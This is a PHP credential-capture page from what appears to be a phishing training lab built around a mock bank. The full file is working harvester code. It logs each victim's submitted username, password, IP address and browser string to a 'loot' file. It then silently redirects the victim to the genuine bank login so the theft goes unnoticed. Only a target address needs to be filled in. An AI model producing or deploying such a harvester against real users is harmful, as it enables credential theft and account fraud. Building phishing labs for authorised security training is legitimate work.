<?php
/* ============================================================
   ATTACKER SITE - Credential capture
   --------------------------------------------------------
   Receives the stolen credentials from the phishing login.php, writes
   them to loot.txt, then bounces the victim to the REAL bank so
   nothing looks wrong (they think they just logged in normally).

   FOR SECURITY TRAINING ONLY.
   ============================================================ */

/* =====================  >>> EDIT THIS <<<  =====================
   Set this to the REAL SwiftBank login on the TARGET Kali box, e.g.
       $REAL_BANK = 'http://192.168.1.156/login.php';
   If you leave the TARGET_IP placeholder below unchanged, the victim
   would be sent to an unreachable host and see a blank page -- which
   is exactly the bug this page now warns you about.
   =============================================================== */
$REAL_BANK = 'http://TARGET_IP/login.php';


if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $username = $_POST['username'] ?? '';
    $password = $_POST['password'] ?? '';
    $ip       = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
    $ua       = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
    $time     = date('Y-m-d H:i:s');

    $line = sprintf(
        "[%s] IP=%s  USER=%s  PASS=%s  UA=%s\n",
        $time, $ip, $username, $password, $ua
    );

    // Append the loot to a local file the attacker can review.
    file_put_contents(__DIR__ . '/loot.txt', $line, FILE_APPEND | LOCK_EX);
}

// Has the trainer actually configured the target IP yet?
$configured = (strpos($REAL_BANK, 'TARGET_IP') === false);
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Signing you in&hellip;</title>
    <link rel="stylesheet" href="assets/style.css">
    <?php if ($configured): ?>
    <!-- Server-independent redirect: works even if JS is disabled. -->
    <meta http-equiv="refresh" content="1;url=<?php echo htmlspecialchars($REAL_BANK, ENT_QUOTES); ?>">
    <?php endif; ?>
</head>
<body>
    <div class="wrap center">
        <div class="card">
            <h1>Signing you in&hellip;</h1>
            <p class="muted">Please wait while we restore your session.</p>

            <?php if ($configured): ?>
                <!-- Visible fallback link so the page is NEVER blank, even if
                     the redirect fails or the target is momentarily down. -->
                <p class="muted">If you are not redirected,
                   <a href="<?php echo htmlspecialchars($REAL_BANK, ENT_QUOTES); ?>">click here to continue</a>.</p>
            <?php else: ?>
                <div class="alert" style="background:#fdecea;color:#b3261e;border:1px solid #f5c6c2;">
                    <strong>Lab not configured.</strong><br>
                    Edit <code>capture.php</code> and set
                    <code>$REAL_BANK</code> to the target bank, e.g.
                    <code>http://&lt;TARGET_IP&gt;/login.php</code>.<br>
                    (Credentials were still captured &mdash; see
                    <a href="stolen.php">stolen.php</a>.)
                </div>
            <?php endif; ?>
        </div>
    </div>

    <?php if ($configured): ?>
    <script>
        // Primary redirect path. The <meta refresh> above is the backup.
        setTimeout(function () {
            window.location = <?php echo json_encode($REAL_BANK); ?>;
        }, 1000);
    </script>
    <?php endif; ?>
</body>
</html>
